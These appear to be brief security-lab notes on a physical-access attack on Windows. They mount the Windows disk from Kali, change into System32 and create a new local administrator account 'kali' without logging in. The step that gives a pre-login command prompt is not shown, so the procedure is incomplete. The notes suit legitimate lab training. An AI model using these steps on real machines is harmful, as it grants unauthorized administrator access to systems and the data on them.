# Physical Access Lab Notes 

**List Disk in Kali**

`fdisk -l`

**Mounting Disk**

`mkdir windows_mount`

`mount -t ntfs /dev/sda2 windows_mount` 

**Change Directory to System32, where all the OS files are stored**

`cd windows_mount/Windows/System32`

**Adding New user called Kali in cmd without logging in**

`net user kali /add`

`net localgroup administrators Kali /add`